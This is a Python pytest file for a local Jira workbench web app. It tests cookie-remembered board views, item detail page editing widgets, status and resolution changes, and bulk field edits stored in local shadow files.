def test_items_page_bare_reload_uses_config_defaults_when_no_cookie_yet(tmp_path: Path) -> None:
    config = WorkbenchConfig(
        projects=(ProjectSettings(key="SAT", default=True, component_field="customfield_10071"),),
        view_swimlane="epic",
    )
    client = _synced_client(tmp_path, config)

    response = client.get("/")

    assert '<option value="epic" selected>Epic</option>' in response.text


def test_items_page_remembers_swimlane_separately_per_board(tmp_path: Path) -> None:
    # Picking a swimlane while on one board, then switching to a different
    # board, must not carry that swimlane over -- switching back to the
    # first board should restore its own remembered swimlane, not whatever
    # the second board last had.
    client = _synced_client(tmp_path)

    client.get("/", params={"board": "", "swimlane": "component"})
    client.get("/", params={"board": "Modified Items"})
    response = client.get("/", params={"board": ""})

    assert '<option value="component" selected>Component</option>' in response.text


def test_items_page_switching_boards_does_not_carry_over_the_previous_boards_filters(tmp_path: Path) -> None:
    import http.cookies
    import json as json_module

    client = _synced_client(tmp_path)

    # First view: no board, swimlane=component.
    client.get("/", params={"board": "", "swimlane": "component"})
    # The sidebar's Board <select> resubmits the whole form -- carrying the
    # stale swimlane=component along -- when switching to a different,
    # never-visited board.
    client.get("/", params={"board": "Modified Items", "swimlane": "component"})

    raw_cookie = http.cookies.SimpleCookie()
    raw_cookie.load(f"jira_wb_last_view={client.cookies['jira_wb_last_view']}")
    cookie = json_module.loads(raw_cookie["jira_wb_last_view"].value)
    # The stale swimlane=component from the previous board must not have
    # been saved under the new board's own remembered state.
    assert "swimlane=component" not in cookie["per_board"]["Modified Items"]


def test_items_page_bare_reload_restores_the_currently_active_boards_filters(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    client.get("/", params={"board": "", "swimlane": "component"})
    client.get("/", params={"board": "Modified Items"})
    response = client.get("/")

    # The *last active* board (Modified Items) wins on a bare reload, not
    # the first board visited in this session.
    aside = response.text[response.text.index("<aside") : response.text.index("</aside>")]
    assert 'id="sidebar-board-scope"' not in aside


def test_items_page_old_format_cookie_does_not_crash(tmp_path: Path) -> None:
    # A cookie set before this per-board JSON scheme existed was a bare
    # urlencoded query string, not JSON -- must be treated as "no cookie
    # yet", not crash the request.
    client = _synced_client(tmp_path)
    client.cookies.set("jira_wb_last_view", "project=SAT&swimlane=component")

    response = client.get("/")

    assert response.status_code == 200


def test_item_detail_page_shows_edit_forms_for_editable_fields(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/items/SAT-1")

    assert 'action="/items/SAT-1/fields"' in response.text
    assert 'action="/items/SAT-1/status"' in response.text
    assert 'action="/items/SAT-1/comments"' in response.text


def test_item_detail_page_hides_revert_and_commit_when_there_is_no_shadow(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/items/SAT-1")

    assert 'action="/items/SAT-1/revert"' not in response.text
    assert 'action="/items/SAT-1/push"' not in response.text
    assert 'class="local-diff"' not in response.text


def test_item_detail_page_shows_revert_and_commit_once_a_shadow_exists(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    set_field(tmp_path, "SAT-1", "summary", "Edited")

    response = client.get("/items/SAT-1")

    revert_start = response.text.index('action="/items/SAT-1/revert"')
    revert_form = response.text[revert_start : revert_start + 300]
    assert 'title="Discard all local unpushed changes for SAT-1"' in revert_form
    assert ">Revert<" in revert_form
    push_start = response.text.index('action="/items/SAT-1/push"')
    push_form = response.text[push_start : push_start + 300]
    assert 'title="Push local changes for SAT-1 to Jira"' in push_form
    assert ">Commit<" in push_form
    assert "Local diff" in response.text


def test_item_detail_page_push_button_shows_a_pending_state_on_submit(tmp_path: Path) -> None:
    # The only feedback during a push used to be the browser tab's own
    # loading spinner -- easy to mistake for the click not registering at
    # all. jiraWbPending swaps the button for an inline spinner as soon as
    # the form submits.
    client = _synced_client(tmp_path)
    set_field(tmp_path, "SAT-1", "summary", "Edited")

    response = client.get("/items/SAT-1")

    push_start = response.text.index('action="/items/SAT-1/push"')
    push_form = response.text[push_start : push_start + 300]
    assert "jiraWbPending(this)" in push_form
    assert "function jiraWbPending(" in response.text


def test_item_detail_page_highlights_a_locally_modified_field(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    set_field(tmp_path, "SAT-1", "summary", "Edited")

    response = client.get("/items/SAT-1")

    summary_start = response.text.index('class="detail-summary')
    assert "modified" in response.text[summary_start : summary_start + 40]
    # Priority wasn't touched -- its grid cell must not get the class too.
    priority_start = response.text.index('name="field" value="priority"')
    priority_div_start = response.text.rindex('<div class="detail-field', 0, priority_start)
    assert "modified" not in response.text[priority_div_start : priority_div_start + 40]


def test_item_detail_page_shows_a_badge_beside_a_modified_fields_label(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    set_field(tmp_path, "SAT-1", "priority", {"name": "High"})

    response = client.get("/items/SAT-1")

    priority_start = response.text.index('name="field" value="priority"')
    priority_div_start = response.text.rindex('<div class="detail-field', 0, priority_start)
    priority_div = response.text[priority_div_start:priority_start]
    assert 'class="modified-badge"' in priority_div
    # Assignee wasn't touched -- no badge should show up in its own label.
    assignee_start = response.text.index('name="field" value="assignee"')
    assignee_div_start = response.text.rindex('<div class="detail-field', 0, assignee_start)
    assignee_div = response.text[assignee_div_start:assignee_start]
    assert 'class="modified-badge"' not in assignee_div


def test_item_detail_page_status_select_reveals_a_resolution_dropdown(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/items/SAT-1")

    status_form_start = response.text.index('action="/items/SAT-1/status"')
    status_form = response.text[status_form_start : status_form_start + 1800]
    assert "Change status</button>" not in status_form
    assert 'class="pill-select"' in status_form
    assert 'name="status"' in status_form
    assert "prompt(" not in status_form
    assert 'class="resolution-picker"' in status_form
    assert 'name="resolution"' in status_form


def test_item_detail_page_status_select_marks_done_category_statuses(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    issue_path = tmp_path / "components/api-team/SAT-1/issue.json"
    issue = read_json(issue_path)
    issue["fields"]["status"] = {"name": "Done", "statusCategory": {"key": "done"}}
    write_json(issue_path, issue)
    build_manifest(tmp_path)

    response = client.get("/items/SAT-1")

    status_form_start = response.text.index('action="/items/SAT-1/status"')
    status_form = response.text[status_form_start : status_form_start + 800]
    data_done_attr = html.unescape(status_form.split('data-done="')[1].split('"')[0])
    assert "Done" in data_done_attr


def test_item_detail_page_text_fields_auto_save_on_blur_with_no_save_button(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/items/SAT-1")

    assert "Save</button>" not in response.text
    assert "Save edit</button>" not in response.text
    # Isolate the Summary field's own <form> so this specifically proves
    # _text_editor_html's onblur guard, not some other row's markup that
    # happens to contain the same literal substring elsewhere on the page.
    summary_form_start = response.text.index('name="field" value="summary"')
    summary_form = response.text[summary_form_start : summary_form_start + 300]
    assert 'onblur="if(this.value!==this.defaultValue)this.form.submit()"' in summary_form


def test_item_detail_page_labels_field_is_a_tag_input_not_checkboxes(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/items/SAT-1")

    labels_section_start = response.text.index('<label>Labels</label>')
    labels_section = response.text[labels_section_start : labels_section_start + 500]
    assert 'type="checkbox"' not in labels_section
    assert 'name="value"' in labels_section
    assert "<datalist" in labels_section


def test_item_detail_page_type_field_is_an_icon_dropdown(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/items/SAT-1")

    type_form_start = response.text.index('name="field" value="type"')
    type_form = response.text[type_form_start : type_form_start + 1200]
    # A native <select> can't render the real per-type SVG icon inside its
    # own <option> list, so Type is a custom icon-select widget instead --
    # a hidden input still carries the value posted to /items/{key}/fields.
    assert 'class="icon-select"' in type_form
    assert 'role="listbox"' in type_form
    assert "<svg" in type_form
    assert 'input type="hidden" name="value" value="Task"' in type_form
    assert 'data-value="Task"' in type_form


def test_item_detail_page_icon_dropdown_has_an_icon_per_option(tmp_path: Path) -> None:
    # SAT-1/SAT-2 (the fixture) are both type "Task" -- add a second synced
    # type so this can prove every *option*, not just the trigger, gets its
    # own icon while the dropdown is open.
    client = _synced_client(tmp_path)
    write_json(
        tmp_path / "components/other/SAT-3/issue.json",
        {"key": "SAT-3", "fields": {"summary": "An epic", "issuetype": {"name": "Epic"}, "status": {"name": "Open"}}},
    )
    build_manifest(tmp_path)

    response = client.get("/items/SAT-1")

    type_form_start = response.text.index('name="field" value="type"')
    type_form = response.text[type_form_start : type_form_start + 1200]
    assert "Epic" in type_form
    assert type_form.count("<svg") > 1


def test_item_detail_page_ships_icon_select_script_only_when_needed(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    editable_response = client.get("/items/SAT-1")
    assert "<script>" in editable_response.text
    assert "function jiraWbIconToggle" in editable_response.text
    assert "function jiraWbIconSelect" in editable_response.text

    write_project_registry(tmp_path, (ProjectSettings(key="SAT", read_only=True),))
    read_only_response = client.get("/items/SAT-1")
    assert "<script>" not in read_only_response.text
    assert "function jiraWbIconToggle" not in read_only_response.text


def test_item_detail_page_read_only_renders_adf_description_as_text(tmp_path: Path) -> None:
    # Regression (#53 review): the read-only branch used display_name, which
    # serialized an ADF description dict to raw JSON.
    client = _synced_client(tmp_path)
    write_project_registry(tmp_path, (ProjectSettings(key="SAT", read_only=True),))
    path = tmp_path / "components/api-team/SAT-1/issue.json"
    issue = read_json(path)
    issue["fields"]["description"] = {
        "type": "doc",
        "version": 1,
        "content": [{"type": "paragraph", "content": [{"type": "text", "text": "Hello ADF"}]}],
    }
    write_json(path, issue)

    response = client.get("/items/SAT-1")

    description = re.search(r'class="detail-description[^"]*".*?<pre>(.*?)</pre>', response.text, re.S)
    assert description is not None
    assert "Hello ADF" in description.group(1)
    assert "&quot;type&quot;" not in description.group(1)
    assert '"type": "doc"' not in response.text


def test_item_detail_page_priority_dropdown_uses_the_same_svg_icons_as_the_items_list(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/items/SAT-1")

    priority_form_start = response.text.index('name="field" value="priority"')
    priority_form = response.text[priority_form_start : priority_form_start + 1200]
    # Real colored SVG icons (PRIORITY_ICONS_SVG, same ones the Items list
    # table renders) for every option, not an emoji substitute.
    assert 'class="icon-select"' in priority_form
    assert "<svg" in priority_form
    assert priority_form.count("<svg") > 1
    assert "⚪" not in priority_form
    assert 'input type="hidden" name="value" value="Medium"' in priority_form


def test_item_detail_page_assignee_shows_an_avatar_circle(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/items/SAT-1")

    assignee_start = response.text.index('name="field" value="assignee"')
    assignee_widget = response.text[assignee_start : assignee_start + 1200]
    assert 'class="avatar-circle"' in assignee_widget
    assert ">SC<" in assignee_widget
    trigger_start = assignee_widget.index('class="icon-select-trigger"')
    trigger_end = assignee_widget.index("</button>", trigger_start)
    # The closed trigger is avatar-only -- no "Serge Colle" name text --
    # but the option row underneath still carries the name so picking a
    # different assignee from the list is never ambiguous.
    assert ">Serge Colle<" not in assignee_widget[trigger_start:trigger_end]
    assert ">Serge Colle<" in assignee_widget[trigger_end:]


def test_item_detail_page_assignee_shows_a_real_photo_when_jira_has_one(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    issue_path = next((tmp_path / "components").glob("*/SAT-1/issue.json"))
    issue = read_json(issue_path)
    issue["fields"]["assignee"] = {
        "displayName": "Serge Colle",
        "avatarUrls": {"32x32": "https://example.com/serge-32.png"},
    }
    write_json(issue_path, issue)
    build_manifest(tmp_path)

    response = client.get("/items/SAT-1")

    assignee_start = response.text.index('name="field" value="assignee"')
    assignee_widget = response.text[assignee_start : assignee_start + 1200]
    assert '<img class="avatar-circle" src="https://example.com/serge-32.png"' in assignee_widget


def test_item_detail_page_parent_dropdown_shows_emoji_not_type_word(tmp_path: Path) -> None:
    # SAT-1's parent (SAT-100) is embedded on SAT-1's own synced issue but
    # was never independently fetchable (see FakeJiraClient), so it can't
    # appear as a real candidate in parent_options() -- this also exercises
    # the "current value not among the candidates" fallback.
    client = _synced_client(tmp_path)

    response = client.get("/items/SAT-1")

    parent_form_start = response.text.index('name="field" value="parent"')
    parent_form = response.text[parent_form_start : parent_form_start + 600]
    assert 'class="pill-select"' in parent_form
    assert 'value="SAT-100"' in parent_form  # the hidden value input carries the real key
    assert "Epic:" not in parent_form


def test_parent_pill_options_splits_bare_key_value_from_emoji_label() -> None:
    values, labels = _parent_pill_options(["Epic: SAT-10 Solution architecture", "Story: SAT-20 Widget"])

    # A leading "" represents "no parent" (see _parent_pill_options'
    # own docstring) -- rendered as "(none)" by the pill-select template's
    # own empty-label fallback, same convention every other single-select
    # pill field already uses.
    assert values == ["", "SAT-10", "SAT-20"]
    assert labels["SAT-10"] == "⚡ SAT-10 Solution architecture"
    assert labels["SAT-20"] == "🔖 SAT-20 Widget"
    assert "" not in labels


def test_item_detail_page_shows_children_before_labels(tmp_path: Path) -> None:
    write_json(
        tmp_path / "components/compA/SAT-1/issue.json",
        {
            "key": "SAT-1",
            "fields": {
                "summary": "The epic",
                "issuetype": {"name": "Epic"},
                "status": {"name": "Open"},
                "labels": ["urgent"],
            },
        },
    )
    write_json(
        tmp_path / "components/compA/SAT-2/issue.json",
        {
            "key": "SAT-2",
            "fields": {
                "summary": "First child",
                "issuetype": {"name": "Story"},
                "status": {"name": "In Progress"},
                "parent": {"key": "SAT-1"},
            },
        },
    )
    write_json(
        tmp_path / "components/compA/SAT-3/issue.json",
        {
            "key": "SAT-3",
            "fields": {
                "summary": "Second child",
                "issuetype": {"name": "Task"},
                "status": {"name": "Done"},
                "parent": {"key": "SAT-1"},
            },
        },
    )
    build_manifest(tmp_path)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/items/SAT-1")

    assert '<label>Children (2)' in response.text
    children_index = response.text.index('class="items-table children-table"')
    children_grid = response.text[children_index:response.text.index('</table>', children_index)]
    for key, summary, status in [('SAT-2', 'First child', 'In Progress'), ('SAT-3', 'Second child', 'Done')]:
        assert f'<a href="/items/{key}">{key}</a>' in children_grid
        assert summary in children_grid
        assert status in children_grid
    # The editable Children grid still precedes Labels.
    labels_index = response.text.index("<label>Labels")
    assert children_index < labels_index


def test_item_detail_page_offers_child_creation_for_a_childless_issue(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/items/SAT-1")

    assert "Children (0)" in response.text
    assert '/items/new?project=SAT&amp;epic=SAT-1' in response.text
    assert 'class="items-table children-table"' not in response.text


def test_item_detail_page_shows_issue_links_as_clickable_grid_rows(tmp_path: Path) -> None:
    write_json(
        tmp_path / "components/compA/SAT-1/issue.json",
        {
            "key": "SAT-1",
            "fields": {
                "summary": "Has links",
                "issuetype": {"name": "Task"},
                "status": {"name": "Open"},
                "issuelinks": [
                    {"type": {"outward": "blocks", "inward": "is blocked by"}, "outwardIssue": {"key": "SAT-900"}},
                    {"type": {"outward": "blocks", "inward": "is blocked by"}, "inwardIssue": {"key": "SAT-100"}},
                ],
            },
        },
    )
    build_manifest(tmp_path)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/items/SAT-1")

    assert '<label>Blocks</label><a href="/items/SAT-900">SAT-900</a></div>' in response.text
    assert '<label>Is blocked by</label><a href="/items/SAT-100">SAT-100</a></div>' in response.text


def test_item_detail_page_shows_created_and_updated_dates(tmp_path: Path) -> None:
    write_json(
        tmp_path / "components/compA/SAT-1/issue.json",
        {
            "key": "SAT-1",
            "fields": {
                "summary": "SAT one",
                "issuetype": {"name": "Task"},
                "status": {"name": "Open"},
                "created": "2025-08-19T14:57:06.203-0400",
                "updated": "2025-11-12T09:29:10.037Z",
            },
        },
    )
    build_manifest(tmp_path)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/items/SAT-1")

    # No reporter/changelog in this fixture -- each combined row falls
    # back to the date alone rather than a dangling "by ".
    assert "<label>Created / Reporter</label>2025-08-19 14:57</div>" in response.text
    assert "<label>Updated / Who</label>2025-11-12 09:29</div>" in response.text
    # Never resolved -- no "Resolved / Who" row at all, not a blank one.
    assert "<label>Resolved / Who</label>" not in response.text


def test_item_detail_page_created_row_includes_the_reporter_when_known(tmp_path: Path) -> None:
    write_json(
        tmp_path / "components/compA/SAT-1/issue.json",
        {
            "key": "SAT-1",
            "fields": {
                "summary": "SAT one",
                "issuetype": {"name": "Task"},
                "status": {"name": "Open"},
                "created": "2025-08-19T14:57:06.203-0400",
                "reporter": {"displayName": "Ada Lovelace"},
            },
        },
    )
    build_manifest(tmp_path)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/items/SAT-1")

    assert "<label>Created / Reporter</label>2025-08-19 14:57 by Ada Lovelace</div>" in response.text
    # Reporter no longer has its own separate row.
    assert "<label>Reporter</label>" not in response.text


def test_item_detail_page_updated_and_resolved_rows_include_who_from_the_changelog(tmp_path: Path) -> None:
    write_json(
        tmp_path / "components/compA/SAT-1/issue.json",
        {
            "key": "SAT-1",
            "fields": {
                "summary": "SAT one",
                "issuetype": {"name": "Task"},
                "status": {"name": "Done"},
                "updated": "2026-07-27T14:24:00.000-0400",
                "resolutiondate": "2025-11-12T09:29:07.495-0500",
            },
            "changelog": {
                "startAt": 0,
                "maxResults": 100,
                "total": 2,
                "histories": [
                    {
                        "author": {"displayName": "Grace Hopper"},
                        "items": [{"field": "resolution", "from": None, "to": "10000", "toString": "Fixed"}],
                    },
                    {"author": {"displayName": "Katherine Johnson"}, "items": [{"field": "assignee"}]},
                ],
            },
        },
    )
    build_manifest(tmp_path)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/items/SAT-1")

    assert "<label>Updated / Who</label>2026-07-27 14:24 by Katherine Johnson</div>" in response.text
    assert "<label>Resolved / Who</label>2025-11-12 09:29 by Grace Hopper</div>" in response.text


def test_item_detail_page_shows_resolved_date_only_when_the_issue_has_one(tmp_path: Path) -> None:
    write_json(
        tmp_path / "components/compA/SAT-1/issue.json",
        {
            "key": "SAT-1",
            "fields": {
                "summary": "SAT one",
                "issuetype": {"name": "Task"},
                "status": {"name": "Done"},
                "resolutiondate": "2025-11-12T09:29:07.495-0500",
            },
        },
    )
    build_manifest(tmp_path)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/items/SAT-1")

    assert "<label>Resolved / Who</label>2025-11-12 09:29</div>" in response.text


def test_item_detail_page_shows_the_resolution_name_only_when_the_issue_has_one(tmp_path: Path) -> None:
    write_json(
        tmp_path / "components/compA/SAT-1/issue.json",
        {
            "key": "SAT-1",
            "fields": {
                "summary": "SAT one",
                "issuetype": {"name": "Task"},
                "status": {"name": "Done"},
                "resolution": {"name": "Won't Do"},
            },
        },
    )
    build_manifest(tmp_path)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/items/SAT-1")

    assert "<label>Resolution</label>Won&#x27;t Do</div>" in response.text


def test_item_detail_page_omits_resolution_row_when_unresolved(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/items/SAT-1")

    assert "<label>Resolution</label>" not in response.text


def test_item_detail_page_uses_a_compact_fields_grid(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/items/SAT-1")

    assert '<div class="detail-fields">' in response.text
    assert '<div class="detail-field">' in response.text
    assert '<div class="detail-field-full">' in response.text


def test_item_detail_page_title_is_plain_key_when_no_parent(tmp_path: Path) -> None:
    write_json(
        tmp_path / "components/compA/SAT-1/issue.json",
        {"key": "SAT-1", "fields": {"summary": "no parent", "issuetype": {"name": "Task"}, "status": {"name": "Open"}}},
    )
    build_manifest(tmp_path)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/items/SAT-1")

    assert "<h1>SAT-1</h1>" in response.text


def test_item_detail_page_title_is_parent_slash_item_and_parent_is_a_link(tmp_path: Path) -> None:
    # SAT-1's parent (SAT-100) is embedded on SAT-1's own synced issue --
    # same fixture the Parent-field tests already rely on.
    client = _synced_client(tmp_path)

    response = client.get("/items/SAT-1")

    assert '<h1><a href="/items/SAT-100">SAT-100</a>/SAT-1</h1>' in response.text


def test_item_detail_page_scopes_options_to_the_items_own_project(tmp_path: Path) -> None:
    # Labels/Type/Priority/Component option lists must only reflect this
    # project's own synced issues, not every locally synced project's --
    # otherwise SAT's editors would offer PLAT's labels/types/components too.
    sync_project(
        SyncConfig(project="SAT", component_field="customfield_10071", jira_dir=tmp_path),
        FakeJiraClient(),
        progress=None,
    )
    write_json(
        tmp_path / "components/other-project/PLAT-1/issue.json",
        {
            "key": "PLAT-1",
            "fields": {
                "summary": "A PLAT issue",
                "issuetype": {"name": "Epic"},
                "status": {"name": "Open"},
                "labels": ["plat-only-label"],
                "priority": {"name": "Medium"},
            },
        },
    )
    build_manifest(tmp_path)
    config = WorkbenchConfig(
        projects=(ProjectSettings(key="SAT", default=True, component_field="customfield_10071"),)
    )
    client = TestClient(create_app(tmp_path, config))

    response = client.get("/items/SAT-1")

    assert "plat-only-label" not in response.text
    type_form_start = response.text.index('name="field" value="type"')
    type_form = response.text[type_form_start : type_form_start + 1200]
    # Positive assertion alongside the negative one -- SAT-1's own type
    # ("Task") must still appear in the icon-select widget, so a scoping
    # bug that empties the options list entirely (falling back to a plain
    # text input, which would also trivially lack "Epic") fails this too.
    assert 'class="icon-select"' in type_form
    assert "Task" in type_form
    assert "Epic" not in type_form


def test_post_item_field_saves_a_text_field(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.post(
        "/items/SAT-1/fields", data={"field": "summary", "value": "Edited via web"}, follow_redirects=False
    )

    assert response.status_code == 303
    assert "flash=Saved" in response.headers["location"]
    shadow = load_shadow(tmp_path, "SAT-1")
    assert shadow["fields"]["summary"] == "Edited via web"


def test_post_item_field_saves_a_multi_value_labels_field(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.post(
        "/items/SAT-1/fields",
        data={"field": "labels", "value": ["alpha", "beta"]},
        follow_redirects=False,
    )

    assert response.status_code == 303
    shadow = load_shadow(tmp_path, "SAT-1")
    assert shadow["fields"]["labels"] == ["alpha", "beta"]


def _mark_status_observed_as_done(tmp_path: Path, key: str, status_name: str) -> None:
    # observed_status_category_map (used to decide whether a resolution
    # applies) reads every locally synced issue's own status dict for a
    # real statusCategory -- not the manifest -- so the fixture issue.json
    # itself needs one of the statuses it's testing to actually carry
    # statusCategory.key == "done".
    path = tmp_path / "components/api-team/SAT-1/issue.json"
    issue = read_json(path)
    issue["fields"]["status"] = {"name": status_name, "statusCategory": {"key": "done"}}
    write_json(path, issue)
    build_manifest(tmp_path)


def test_post_item_status_change_with_resolution_on_a_done_status(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    _mark_status_observed_as_done(tmp_path, "SAT-1", "Done")

    response = client.post(
        "/items/SAT-1/status", data={"status": "Done", "resolution": "Fixed"}, follow_redirects=False
    )

    assert response.status_code == 303
    shadow = load_shadow(tmp_path, "SAT-1")
    assert shadow["fields"]["status"] == "Done"
    assert shadow["statusChange"] == {"resolution": "Fixed"}


def _write_review_status_in_two_projects(tmp_path: Path, sat_category: str, oth_category: str) -> None:
    # "Review" is Done in one project's workflow and in progress in the
    # other's -- the shape a global status->category map gets wrong.
    sat_path = tmp_path / "components/api-team/SAT-1/issue.json"
    sat = read_json(sat_path)
    sat["fields"]["status"] = {"name": "Review", "statusCategory": {"key": sat_category}}
    write_json(sat_path, sat)
    oth = json.loads(json.dumps(sat))
    oth["key"] = "OTH-1"
    oth["fields"]["project"] = {"key": "OTH"}
    oth["fields"]["status"] = {"name": "Review", "statusCategory": {"key": oth_category}}
    write_json(tmp_path / "components/api-team/OTH-1/issue.json", oth)
    build_manifest(tmp_path)


# Both orientations, so the result cannot depend on which project's row a
# global map would happen to keep.
_TWO_PROJECT_REVIEW_CATEGORIES = [("done", "indeterminate"), ("indeterminate", "done")]


@pytest.mark.parametrize(("sat_category", "oth_category"), _TWO_PROJECT_REVIEW_CATEGORIES)
@pytest.mark.parametrize("route", ["single", "bulk"])
def test_post_status_resolution_uses_the_issues_own_project_category(
    tmp_path: Path, sat_category: str, oth_category: str, route: str
) -> None:
    # Regression (#53 review): the status->category map was global.
    client = _synced_client(tmp_path)
    _write_review_status_in_two_projects(tmp_path, sat_category, oth_category)

    for key in ("SAT-1", "OTH-1"):
        if route == "single":
            response = client.post(
                f"/items/{key}/status", data={"status": "Review", "resolution": "Fixed"}, follow_redirects=False
            )
        else:
            response = client.post(
                "/items/bulk-fields",
                data={"keys": [key], "bulk_field": "status", "status_value": "Review", "resolution": "Fixed"},
                follow_redirects=False,
            )
        assert response.status_code == 303

    for key, category in {"SAT-1": sat_category, "OTH-1": oth_category}.items():
        status_change = load_shadow(tmp_path, key).get("statusChange") or {}
        assert status_change.get("resolution") == ("Fixed" if category == "done" else None), key


@pytest.mark.parametrize(("sat_category", "oth_category"), _TWO_PROJECT_REVIEW_CATEGORIES)
def test_item_detail_status_widget_marks_done_by_the_issues_own_project(
    tmp_path: Path, sat_category: str, oth_category: str
) -> None:
    client = _synced_client(tmp_path)
    _write_review_status_in_two_projects(tmp_path, sat_category, oth_category)

    for key, category in {"SAT-1": sat_category, "OTH-1": oth_category}.items():
        page = client.get(f"/items/{key}").text
        done_attr = re.search(r'data-done="([^"]*)"', page)
        assert done_attr is not None, key
        assert ("Review" in json.loads(html.unescape(done_attr.group(1)))) == (category == "done"), key


def test_post_item_status_change_to_non_done_status_clears_stale_resolution(tmp_path: Path) -> None:
    # Deliberate fix over the TUI's own _edit_status, which only clears a
    # resolution when a new one is given -- moving off a done status must
    # actively clear whatever resolution is already recorded, not leave it
    # lingering in the shadow.
    client = _synced_client(tmp_path)
    _mark_status_observed_as_done(tmp_path, "SAT-1", "Done")
    set_field(tmp_path, "SAT-1", "status", "Done")
    set_status_change(tmp_path, "SAT-1", resolution="Fixed")

    response = client.post("/items/SAT-1/status", data={"status": "Open"}, follow_redirects=False)

    assert response.status_code == 303
    shadow = load_shadow(tmp_path, "SAT-1")
    assert "statusChange" not in shadow


def test_post_bulk_fields_sets_priority_on_every_selected_item(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.post(
        "/items/bulk-fields",
        data={"keys": ["SAT-1", "SAT-2"], "bulk_field": "priority", "priority_value": "High"},
        follow_redirects=False,
    )

    assert response.status_code == 303
    assert "flash=Updated+2+item" in response.headers["location"]
    assert load_shadow(tmp_path, "SAT-1")["fields"]["priority"] == {"name": "High"}
    assert load_shadow(tmp_path, "SAT-2")["fields"]["priority"] == {"name": "High"}


def test_post_bulk_fields_status_transition_to_done_stages_a_resolution(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)
    _mark_status_observed_as_done(tmp_path, "SAT-1", "Done")

    response = client.post(
        "/items/bulk-fields",
        data={"keys": ["SAT-1"], "bulk_field": "status", "status_value": "Done", "resolution": "Fixed"},
        follow_redirects=False,
    )

    assert response.status_code == 303
    shadow = load_shadow(tmp_path, "SAT-1")
    assert shadow["fields"]["status"] == "Done"
    assert shadow["statusChange"] == {"resolution": "Fixed"}


def test_post_bulk_fields_assignee_accepts_the_unassigned_sentinel(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.post(
        "/items/bulk-fields",
        data={"keys": ["SAT-1"], "bulk_field": "assignee", "assignee_value": "(unassigned)"},
        follow_redirects=False,
    )

    assert response.status_code == 303
    # encode_edit_value's own "(unassigned)" -> "" convention, same as a
    # single-row assignee edit.
    assert load_shadow(tmp_path, "SAT-1")["fields"]["assignee"] == ""


def test_post_bulk_fields_component_single_select_project_truncates_extra_values(tmp_path: Path) -> None:
    # SAT is configured with a custom (single-select) component field --
    # picking more than one value in the bulk bar's multi-select control
    # only ever stages the first one for a project that can't hold more
    # than one, same truncation the Items list's own row widget applies.
    client = _synced_client(tmp_path)

    response = client.post(
        "/items/bulk-fields",
        data={
            "keys": ["SAT-1"],
            "bulk_field": "component",
            "component_value": ["helm-chart", "training"],
        },
        follow_redirects=False,
    )

    assert response.status_code == 303
    assert load_shadow(tmp_path, "SAT-1")["fields"]["customfield_10071"] == {"value": "helm-chart"}


def test_post_bulk_fields_component_native_multi_value_project_keeps_every_value(tmp_path: Path) -> None:
    write_json(
        tmp_path / "components/compA/SAT-1/issue.json",
        {"key": "SAT-1", "fields": {"summary": "one", "issuetype": {"name": "Task"}, "status": {"name": "Open"}}},
    )
    build_manifest(tmp_path)
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.post(
        "/items/bulk-fields",
        data={"keys": ["SAT-1"], "bulk_field": "component", "component_value": ["helm-chart", "training"]},
        follow_redirects=False,
    )

    assert response.status_code == 303
    assert load_shadow(tmp_path, "SAT-1")["fields"]["components"] == [{"name": "helm-chart"}, {"name": "training"}]


def test_post_bulk_fields_fixversions_multi_select_project_keeps_every_value(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.post(
        "/items/bulk-fields",
        data={
            "keys": ["SAT-1"],
            "bulk_field": "fixVersions",
            "fixversions_value": ["kube 1.3.0", "kube 1.4.0"],
        },
        follow_redirects=False,
    )

    assert response.status_code == 303
    assert load_shadow(tmp_path, "SAT-1")["fields"]["fixVersions"] == [
        {"name": "kube 1.3.0"},
        {"name": "kube 1.4.0"},
    ]


def test_post_bulk_fields_fixversions_single_select_project_truncates_extra_values(tmp_path: Path) -> None:
    config = WorkbenchConfig(
        projects=(
            ProjectSettings(
                key="SAT", default=True, component_field="customfield_10071", fix_version_single_select=True
            ),
        )
    )
    client = _synced_client(tmp_path, config)

    response = client.post(
        "/items/bulk-fields",
        data={
            "keys": ["SAT-1"],
            "bulk_field": "fixVersions",
            "fixversions_value": ["kube 1.3.0", "kube 1.4.0"],
        },
        follow_redirects=False,
    )

    assert response.status_code == 303
    assert load_shadow(tmp_path, "SAT-1")["fields"]["fixVersions"] == [{"name": "kube 1.3.0"}]


